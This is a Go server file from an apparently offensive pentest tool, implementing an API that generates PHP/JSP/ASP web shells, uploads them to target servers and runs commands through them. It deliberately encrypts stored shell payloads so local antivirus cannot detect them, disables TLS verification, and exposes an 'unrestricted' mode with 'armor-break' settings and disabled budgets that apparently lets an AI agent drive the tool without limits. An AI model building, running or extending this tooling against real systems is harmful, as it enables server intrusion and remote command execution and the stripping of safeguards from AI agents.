package server

import (
	"bytes"
	"compress/flate"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/jaykwok/artex/db"
	"github.com/jaykwok/artex/purge"
	"github.com/jaykwok/artex/webshell"
)

// ---- web-shell workbench HTTP API ----
//
// The workbench is deliberately isolated from regular pentest tasks:
//   - task mode 'shell' tasks are listed only by /api/shell/tasks (and
//     /api/tasks?mode=shell); /api/tasks hides them by default.
//   - generated payloads are kept in SQLite in a compressed+base64 (non-plaintext)
//     form and only decoded in memory for upload/download. Plaintext shell files
//     on disk are deleted by local AV real-time scanning (e.g. Trojan/PHP.WebShell.a).
//   - shell records live in the webshells table and never touch regular findings.

const shellExecOutputLimit = 64 * 1024
const shellStoredOutputLimit = 4000

type shellGenerateResponse struct {
	Generated *webshell.Generated `json:"generated"`
	Record    *db.WebShell        `json:"record,omitempty"`
	Path      string              `json:"path"`
	Preview   string              `json:"preview"`
}

// shellDir returns the artifact directory for a task (taskID 0 = workbench root).
func (s *Server) shellDir(taskID int64) string {
	dir := filepath.Join(s.m.dir, "shells")
	if taskID > 0 {
		dir = filepath.Join(dir, "task-"+strconv.FormatInt(taskID, 10))
	}
	return dir
}

func (s *Server) shellDirForTaskIDString(taskID string) int64 {
	id, err := strconv.ParseInt(strings.TrimSpace(taskID), 10, 64)
	if err != nil || id < 0 {
		return 0
	}
	return id
}

const (
	payloadEncodingAEAD   = "aead-v1"
	payloadEncodingLegacy = "flate-b64"
)

func sha256Hex(data []byte) string {
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:])
}

// shellPayloadKey loads (or creates once) the 32-byte AES-256-GCM key stored
// separately from the SQLite database at <data>/keys/webshell.key.
func (s *Server) shellPayloadKey() ([]byte, error) {
	if s == nil || s.m == nil || strings.TrimSpace(s.m.dir) == "" {
		return nil, errors.New("webshell payload: data dir unavailable")
	}
	dir := filepath.Join(s.m.dir, "keys")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return nil, err
	}
	path := filepath.Join(dir, "webshell.key")
	if b, err := os.ReadFile(path); err == nil {
		if len(b) == 32 {
			return b, nil
		}
		return nil, fmt.Errorf("webshell payload: key file has %d bytes, want 32", len(b))
	} else if !errors.Is(err, os.ErrNotExist) {
		return nil, err
	}
	key := make([]byte, 32)
	if _, err := rand.Read(key); err != nil {
		return nil, err
	}
	f, err := os.OpenFile(path, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err != nil {
		if errors.Is(err, os.ErrExist) {
			b, rerr := os.ReadFile(path)
			if rerr != nil {
				return nil, rerr
			}
			if len(b) != 32 {
				return nil, fmt.Errorf("webshell payload: concurrent key file has %d bytes", len(b))
			}
			return b, nil
		}
		return nil, err
	}
	_, werr := f.Write(key)
	cerr := f.Close()
	if werr != nil {
		return nil, werr
	}
	if cerr != nil {
		return nil, cerr
	}
	return key, nil
}

// encodeShellPayload encrypts the artifact with AES-256-GCM before storing it
// in SQLite (ciphertext is base64 text). No plaintext signature sits in the DB
// or WAL; the key lives in a separate file. It also returns the SHA-256 of the
// plaintext for integrity checks on decode.
func (s *Server) encodeShellPayload(raw []byte) (encoded []byte, encoding, sum string, err error) {
	key, err := s.shellPayloadKey()
	if err != nil {
		return nil, "", "", err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, "", "", err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, "", "", err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return nil, "", "", err
	}
	sealed := gcm.Seal(nonce, nonce, raw, nil)
	return []byte(base64.StdEncoding.EncodeToString(sealed)), payloadEncodingAEAD, sha256Hex(raw), nil
}

// decodeShellPayload reverses encodeShellPayload in memory only. Legacy
// "flate-b64" payloads from v1.1.2 builds remain readable.
func (s *Server) decodeShellPayload(rec *db.WebShell) ([]byte, error) {
	if rec == nil || len(rec.Payload) == 0 {
		return nil, errors.New("webshell payload: empty")
	}
	enc := strings.ToLower(strings.TrimSpace(rec.PayloadEncoding))
	var raw []byte
	switch enc {
	case "", payloadEncodingLegacy:
		plain, err := decodeLegacyShellPayload(rec.Payload)
		if err != nil {
			return nil, err
		}
		raw = plain
	case payloadEncodingAEAD:
		key, err := s.shellPayloadKey()
		if err != nil {
			return nil, err
		}
		block, err := aes.NewCipher(key)
		if err != nil {
			return nil, err
		}
		gcm, err := cipher.NewGCM(block)
		if err != nil {
			return nil, err
		}
		blob, err := base64.StdEncoding.DecodeString(strings.TrimSpace(string(rec.Payload)))
		if err != nil {
			return nil, fmt.Errorf("webshell payload: base64: %w", err)
		}
		ns := gcm.NonceSize()
		if len(blob) < ns {
			return nil, errors.New("webshell payload: ciphertext too short")
		}
		plain, err := gcm.Open(nil, blob[:ns], blob[ns:], nil)
		if err != nil {
			return nil, fmt.Errorf("webshell payload: decrypt: %w", err)
		}
		raw = plain
	default:
		return nil, fmt.Errorf("webshell payload: unsupported encoding %q", rec.PayloadEncoding)
	}
	if want := strings.ToLower(strings.TrimSpace(rec.PayloadSHA256)); want != "" {
		if got := sha256Hex(raw); got != want {
			return nil, fmt.Errorf("webshell payload: sha256 mismatch (got %s want %s)", got, want)
		}
	}
	return raw, nil
}

func decodeLegacyShellPayload(enc []byte) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(string(enc)))
	if err != nil {
		return nil, fmt.Errorf("webshell payload: base64: %w", err)
	}
	zr := flate.NewReader(bytes.NewReader(raw))
	defer zr.Close()
	out, err := io.ReadAll(io.LimitReader(zr, 16<<20))
	if err != nil {
		return nil, fmt.Errorf("webshell payload: inflate: %w", err)
	}
	return out, nil
}

func clipRunes(s string, n int) string {
	s = strings.TrimSpace(s)
	if n <= 0 {
		return s
	}
	r := []rune(s)
	if len(r) <= n {
		return s
	}
	return string(r[:n]) + "…"
}

func (s *Server) webShellByID(raw string) (*db.WebShell, error) {
	id, err := strconv.ParseInt(strings.TrimSpace(raw), 10, 64)
	if err != nil || id <= 0 {
		return nil, fmt.Errorf("webshell id 无效: %q", raw)
	}
	if s.m == nil || s.m.pg == nil {
		return nil, errors.New("db unavailable")
	}
	return s.m.pg.GetWebShell(id)
}

func (s *Server) webShellTemplatesPayload() (map[string]any, error) {
	templates, err := s.m.pg.ListWebShellTemplates()
	if err != nil {
		return nil, err
	}
	return map[string]any{
		"presets":   webshell.Presets(),
		"templates": templates,
		"languages": []string{webshell.LangPHP, webshell.LangJSP, webshell.LangASP, webshell.LangASPX},
		"protocols": []string{webshell.ProtoRaw, webshell.ProtoBase64, webshell.ProtoGzinflate, webshell.ProtoXOR, webshell.ProtoBehinder, webshell.ProtoCmd},
	}, nil
}

// generateShellRecord renders a shell, writes it under <data>/shells, and
// optionally registers the generated file as a managed webshell record.
func (s *Server) generateShellRecord(taskID int64, req webshell.GenerateRequest, templateID int64, name string, register bool) (*shellGenerateResponse, error) {
	if taskID < 0 {
		return nil, errors.New("task_id must be >= 0")
	}
	if templateID > 0 {
		tpl, err := s.m.pg.GetWebShellTemplate(templateID)
		if err != nil {
			return nil, err
		}
		if tpl == nil {
			return nil, fmt.Errorf("template %d not found", templateID)
		}
		req.Template = tpl.Content
		if strings.TrimSpace(req.Language) == "" {
			req.Language = tpl.Language
		}
		if strings.TrimSpace(req.Tool) == "" {
			req.Tool = tpl.Tool
		}
		if strings.TrimSpace(req.Protocol) == "" {
			req.Protocol = tpl.Protocol
		}
		if strings.TrimSpace(req.Param) == "" {
			req.Param = tpl.Param
		}
	}
	gen, err := webshell.Generate(req)
	if err != nil {
		return nil, err
	}
	// Do NOT write the generated shell to disk: local AV scans plaintext
	// webshells and deletes them immediately. The encrypted payload travels in
	// the webshell record and is decoded only in memory for upload/download.
	payload, payloadEnc, payloadSum, err := s.encodeShellPayload(gen.Content)
	if err != nil {
		return nil, err
	}
	out := &shellGenerateResponse{
		Generated: gen,
		Preview:   clipRunes(string(gen.Content), 1200),
	}
	if register {
		rec := &db.WebShell{
			TaskID:          taskID,
			Name:            strings.TrimSpace(name),
			Filename:        gen.Filename,
			Method:          "POST",
			Language:        gen.Language,
			Tool:            gen.Tool,
			Protocol:        gen.Protocol,
			Param:           gen.Param,
			Payload:         payload,
			PayloadEncoding: payloadEnc,
			PayloadSHA256:   payloadSum,
			Headers:         map[string]string{},
			Status:          "generated",
			Notes:           gen.Notes,
		}
		if rec.Name == "" {
			rec.Name = gen.Filename
		}
		if k := strings.TrimSpace(req.Key); k != "" {
			rec.SecretKey = webshell.Key16(k)
		} else if p, ok := webshell.FindPreset(gen.Preset); ok && p.NeedsKey {
			rec.SecretKey = webshell.DefaultKey
		}
		created, err := s.m.pg.CreateWebShell(rec)
		if err != nil {
			return nil, err
		}
		out.Record = created
	}
	return out, nil
}

func execTemplateForWebShell(rec *db.WebShell) string {
	if rec == nil {
		return ""
	}
	if strings.TrimSpace(rec.ExecTemplate) != "" {
		return rec.ExecTemplate
	}
	if rec.Protocol == webshell.ProtoCmd {
		return ""
	}
	return webshell.DefaultExecTemplate(rec.Language)
}

func shellRequestSpec(rec *db.WebShell, timeoutSeconds int) webshell.RequestSpec {
	return webshell.RequestSpec{
		URL:            rec.URL,
		Method:         rec.Method,
		Protocol:       rec.Protocol,
		Param:          rec.Param,
		Key:            rec.SecretKey,
		Headers:        rec.Headers,
		ExecTemplate:   execTemplateForWebShell(rec),
		TimeoutSeconds: timeoutSeconds,
		Insecure:       true,
	}
}

type shellOpResponse struct {
	OK     bool         `json:"ok"`
	Output string       `json:"output,omitempty"`
	Error  string       `json:"error,omitempty"`
	Record *db.WebShell `json:"record,omitempty"`
	Status int          `json:"status,omitempty"`
	Body   string       `json:"body,omitempty"`
}

func (s *Server) refreshShellRecord(id int64) *db.WebShell {
	rec, err := s.m.pg.GetWebShell(id)
	if err != nil {
		return nil
	}
	return rec
}

// testShellRecord pings the shell and persists connected/dead status.
func (s *Server) testShellRecord(ctx context.Context, rec *db.WebShell) shellOpResponse {
	if rec == nil {
		return shellOpResponse{Error: "webshell record is nil"}
	}
	if strings.TrimSpace(rec.URL) == "" {
		return shellOpResponse{Error: "webshell URL 尚未填写（生成后需先上传并把 URL 填回记录）", Record: rec}
	}
	client := webshell.NewClient(20*time.Second, true)
	out, err := client.Ping(ctx, shellRequestSpec(rec, 20))
	if err != nil {
		msg := err.Error()
		_ = s.m.pg.TouchWebShell(rec.ID, "dead", clipRunes(msg, shellStoredOutputLimit))
		return shellOpResponse{OK: false, Error: msg, Output: clipRunes(out, shellExecOutputLimit), Record: s.refreshShellRecord(rec.ID)}
	}
	_ = s.m.pg.TouchWebShell(rec.ID, "connected", clipRunes(out, shellStoredOutputLimit))
	return shellOpResponse{OK: true, Output: clipRunes(out, shellExecOutputLimit), Record: s.refreshShellRecord(rec.ID)}
}

// execShellRecord runs one command through the shell and persists the result.
func (s *Server) execShellRecord(ctx context.Context, rec *db.WebShell, command string) shellOpResponse {
	if rec == nil {
		return shellOpResponse{Error: "webshell record is nil"}
	}
	command = strings.TrimSpace(command)
	if command == "" {
		return shellOpResponse{Error: "command 不能为空", Record: rec}
	}
	if len(command) > 16*1024 {
		return shellOpResponse{Error: "command 过长（上限 16KB）", Record: rec}
	}
	if strings.TrimSpace(rec.URL) == "" {
		return shellOpResponse{Error: "webshell URL 尚未填写", Record: rec}
	}
	client := webshell.NewClient(30*time.Second, true)
	out, err := client.Exec(ctx, shellRequestSpec(rec, 30), command)
	if err != nil {
		msg := err.Error()
		_ = s.m.pg.TouchWebShell(rec.ID, "dead", clipRunes(msg, shellStoredOutputLimit))
		return shellOpResponse{OK: false, Error: msg, Output: clipRunes(out, shellExecOutputLimit), Record: s.refreshShellRecord(rec.ID)}
	}
	_ = s.m.pg.TouchWebShell(rec.ID, "connected", clipRunes(out, shellStoredOutputLimit))
	return shellOpResponse{OK: true, Output: clipRunes(out, shellExecOutputLimit), Record: s.refreshShellRecord(rec.ID)}
}

// ---- handlers ----

// shellModeInfo exposes the live 无限制 mode status (built-in 破甲 settings and
// the conversation entry point) for the workbench status card.
func (s *Server) shellModeInfo(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{
		"mode":         "unrestricted",
		"task_mode":    db.TaskModeShell,
		"display_name": "无限制",
		"purge":        purge.Info(),
		"stats":        purge.Stats(),
		"chat_tool":    `spawn_task(mode="unrestricted")`,
		"budgets":      "disabled",
	})
}

func (s *Server) shellListTemplates(w http.ResponseWriter, r *http.Request) {
	payload, err := s.webShellTemplatesPayload()
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, payload)
}

func (s *Server) shellCreateTemplate(w http.ResponseWriter, r *http.Request) {
	var tpl db.WebShellTemplate
	if err := json.NewDecoder(r.Body).Decode(&tpl); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	created, err := s.m.pg.CreateWebShellTemplate(&tpl)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 201, created)
}

func (s *Server) shellDeleteTemplate(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.ParseInt(r.PathValue("id"), 10, 64)
	if err != nil || id <= 0 {
		writeErr(w, 400, "invalid template id")
		return
	}
	if err := s.m.pg.DeleteWebShellTemplate(id); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"deleted": true, "id": id})
}

func (s *Server) shellListWebShells(w http.ResponseWriter, r *http.Request) {
	taskID := int64(0)
	if raw := strings.TrimSpace(r.URL.Query().Get("task_id")); raw != "" {
		id, err := strconv.ParseInt(raw, 10, 64)
		if err != nil || id < 0 {
			writeErr(w, 400, "invalid task_id")
			return
		}
		taskID = id
	}
	list, err := s.m.pg.ListWebShells(taskID)
	if err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"webshells": list})
}

func (s *Server) shellGetWebShell(w http.ResponseWriter, r *http.Request) {
	rec, err := s.webShellByID(r.PathValue("id"))
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	if rec == nil {
		writeErr(w, 404, "webshell not found")
		return
	}
	writeJSON(w, 200, rec)
}

func (s *Server) shellCreateWebShell(w http.ResponseWriter, r *http.Request) {
	var rec db.WebShell
	if err := json.NewDecoder(r.Body).Decode(&rec); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	rec.ID = 0
	if strings.TrimSpace(rec.Name) == "" {
		rec.Name = strings.TrimSpace(rec.URL)
	}
	if strings.TrimSpace(rec.Name) == "" {
		rec.Name = "webshell"
	}
	created, err := s.m.pg.CreateWebShell(&rec)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 201, created)
}

func (s *Server) shellUpdateWebShell(w http.ResponseWriter, r *http.Request) {
	rec, err := s.webShellByID(r.PathValue("id"))
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	if rec == nil {
		writeErr(w, 404, "webshell not found")
		return
	}
	pathID := rec.ID
	if err := json.NewDecoder(r.Body).Decode(rec); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	rec.ID = pathID
	updated, err := s.m.pg.UpdateWebShell(rec)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, updated)
}

func (s *Server) shellDeleteWebShell(w http.ResponseWriter, r *http.Request) {
	rec, err := s.webShellByID(r.PathValue("id"))
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	if rec == nil {
		writeErr(w, 404, "webshell not found")
		return
	}
	if err := s.m.pg.DeleteWebShell(rec.ID); err != nil {
		writeErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]any{"deleted": true, "id": rec.ID})
}

func (s *Server) shellDownloadWebShell(w http.ResponseWriter, r *http.Request) {
	rec, err := s.webShellByID(r.PathValue("id"))
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	if rec == nil {
		writeErr(w, 404, "webshell not found")
		return
	}
	var (
		data []byte
		name string
	)
	switch {
	case len(rec.Payload) > 0:
		decoded, derr := s.decodeShellPayload(rec)
		if derr != nil {
			writeErr(w, 500, derr.Error())
			return
		}
		data = decoded
		name = rec.Filename
	case strings.TrimSpace(rec.LocalPath) != "":
		raw, rerr := os.ReadFile(rec.LocalPath)
		if rerr != nil {
			writeErr(w, 404, "本地文件不可读: "+rerr.Error())
			return
		}
		data = raw
		name = filepath.Base(rec.LocalPath)
	default:
		writeErr(w, 404, "该记录没有 payload 或本地文件")
		return
	}
	if strings.TrimSpace(name) == "" {
		name = "shell.bin"
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Header().Set("Content-Disposition", fmt.Sprintf("attachment; filename=%q", name))
	w.Header().Set("Content-Length", strconv.Itoa(len(data)))
	_, _ = w.Write(data)
}

type shellGenerateAPIRequest struct {
	webshell.GenerateRequest
	TaskID     int64  `json:"task_id"`
	Name       string `json:"name"`
	TemplateID int64  `json:"template_id"`
	Register   *bool  `json:"register"`
}

func (s *Server) shellGenerateWebShell(w http.ResponseWriter, r *http.Request) {
	var req shellGenerateAPIRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	register := req.Register == nil || *req.Register
	out, err := s.generateShellRecord(req.TaskID, req.GenerateRequest, req.TemplateID, req.Name, register)
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 201, out)
}

func (s *Server) shellTestWebShell(w http.ResponseWriter, r *http.Request) {
	rec, err := s.webShellByID(r.PathValue("id"))
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	if rec == nil {
		writeErr(w, 404, "webshell not found")
		return
	}
	writeJSON(w, 200, s.testShellRecord(r.Context(), rec))
}

func (s *Server) shellExecWebShell(w http.ResponseWriter, r *http.Request) {
	rec, err := s.webShellByID(r.PathValue("id"))
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	if rec == nil {
		writeErr(w, 404, "webshell not found")
		return
	}
	var req struct {
		Command string `json:"command"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	writeJSON(w, 200, s.execShellRecord(r.Context(), rec, req.Command))
}

type shellUploadAPIRequest struct {
	URL            string            `json:"url"`
	Field          string            `json:"field"`
	Filename       string            `json:"filename"`
	Method         string            `json:"method"`
	Fields         map[string]string `json:"fields"`
	Headers        map[string]string `json:"headers"`
	TimeoutSeconds int               `json:"timeout_seconds"`
	LocalPath      string            `json:"local_path"`
}

// localDataPath resolves a filesystem path and requires it to stay inside the
// ARNOEX data directory (the workbench only uploads artifacts it owns).
func (s *Server) localDataPath(p string) (string, error) {
	base, err := filepath.Abs(s.m.dir)
	if err != nil {
		return "", err
	}
	abs, err := filepath.Abs(p)
	if err != nil {
		return "", err
	}
	rel, err := filepath.Rel(base, abs)
	if err != nil || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) {
		return "", errors.New("local_path 必须位于 ARNOEX data 目录内")
	}
	return abs, nil
}

func (s *Server) shellUploadWebShell(w http.ResponseWriter, r *http.Request) {
	rec, err := s.webShellByID(r.PathValue("id"))
	if err != nil {
		writeErr(w, 400, err.Error())
		return
	}
	if rec == nil {
		writeErr(w, 404, "webshell not found")
		return
	}
	var req shellUploadAPIRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeErr(w, 400, "bad json: "+err.Error())
		return
	}
	res := s.uploadShellFile(r.Context(), rec, req)
	writeJSON(w, 200, res)
}

func (s *Server) uploadShellFile(ctx context.Context, rec *db.WebShell, req shellUploadAPIRequest) shellOpResponse {
	if strings.TrimSpace(req.URL) == "" {
		return shellOpResponse{Error: "上传目标 url 不能为空", Record: rec}
	}
	var (
		content  []byte
		filename string
	)
	readLocal := func(path string) error {
		abs, err := s.localDataPath(path)
		if err != nil {
			return err
		}
		st, err := os.Stat(abs)
		if err != nil {
			return fmt.Errorf("读取本地文件失败: %w", err)
		}
		if st.IsDir() || st.Size() > 8<<20 {
			return errors.New("本地文件无效或超过 8MiB")
		}
		b, err := os.ReadFile(abs)
		if err != nil {
			return fmt.Errorf("读取本地文件失败: %w", err)
		}
		content = b
		filename = filepath.Base(abs)
		return nil
	}
	switch {
	case strings.TrimSpace(req.LocalPath) != "":
		if err := readLocal(req.LocalPath); err != nil {
			return shellOpResponse{Error: err.Error(), Record: rec}
		}
	case len(rec.Payload) > 0:
		decoded, err := s.decodeShellPayload(rec)
		if err != nil {
			return shellOpResponse{Error: err.Error(), Record: rec}
		}
		content = decoded
		filename = rec.Filename
	case strings.TrimSpace(rec.LocalPath) != "":
		if err := readLocal(rec.LocalPath); err != nil {
			return shellOpResponse{Error: err.Error(), Record: rec}
		}
	default:
		return shellOpResponse{Error: "没有可上传的 shell payload 或本地文件（先 webshell_generate 或登记 local_path）", Record: rec}
	}
	if len(content) > 8<<20 {
		return shellOpResponse{Error: "payload 超过 8MiB", Record: rec}
	}
	if name := strings.TrimSpace(req.Filename); name != "" {
		filename = name
	}
	if filename == "" {
		filename = "shell.php"
	}
	headers := map[string]string{}
	for k, v := range rec.Headers {
		headers[k] = v
	}
	for k, v := range req.Headers {
		headers[k] = v
	}
	timeout := req.TimeoutSeconds
	if timeout <= 0 {
		timeout = 30
	}
	res, err := webshell.Upload(ctx, webshell.UploadRequest{
		URL:            strings.TrimSpace(req.URL),
		Method:         req.Method,
		Field:          req.Field,
		Filename:       filename,
		Content:        content,
		Fields:         req.Fields,
		Headers:        headers,
		TimeoutSeconds: timeout,
		Insecure:       true,
	})
	if err != nil {
		_ = s.m.pg.TouchWebShell(rec.ID, rec.Status, clipRunes(err.Error(), shellStoredOutputLimit))
		return shellOpResponse{OK: false, Error: err.Error(), Record: s.refreshShellRecord(rec.ID)}
	}
	out := shellOpResponse{
		OK:     res.Status >= 200 && res.Status < 300,
		Status: res.Status,
		Body:   clipRunes(res.Body, shellExecOutputLimit),
		Output: clipRunes(res.Body, shellExecOutputLimit),
	}
	status := rec.Status
	if out.OK {
		status = "uploaded"
	}
	_ = s.m.pg.TouchWebShell(rec.ID, status, clipRunes(res.Body, shellStoredOutputLimit))
	if out.OK && strings.TrimSpace(rec.RemotePath) == "" {
		// Remember where the generated payload landed (operator still sets the
		// final shell URL after any rename/move on the target).
		if rec2, err := s.m.pg.GetWebShell(rec.ID); err == nil && rec2 != nil {
			rec2.RemotePath = strings.TrimSpace(req.URL)
			_, _ = s.m.pg.UpdateWebShell(rec2)
		}
	}
	out.Record = s.refreshShellRecord(rec.ID)
	if !out.OK && out.Error == "" {
		out.Error = fmt.Sprintf("upload HTTP %d", res.Status)
	}
	return out
}
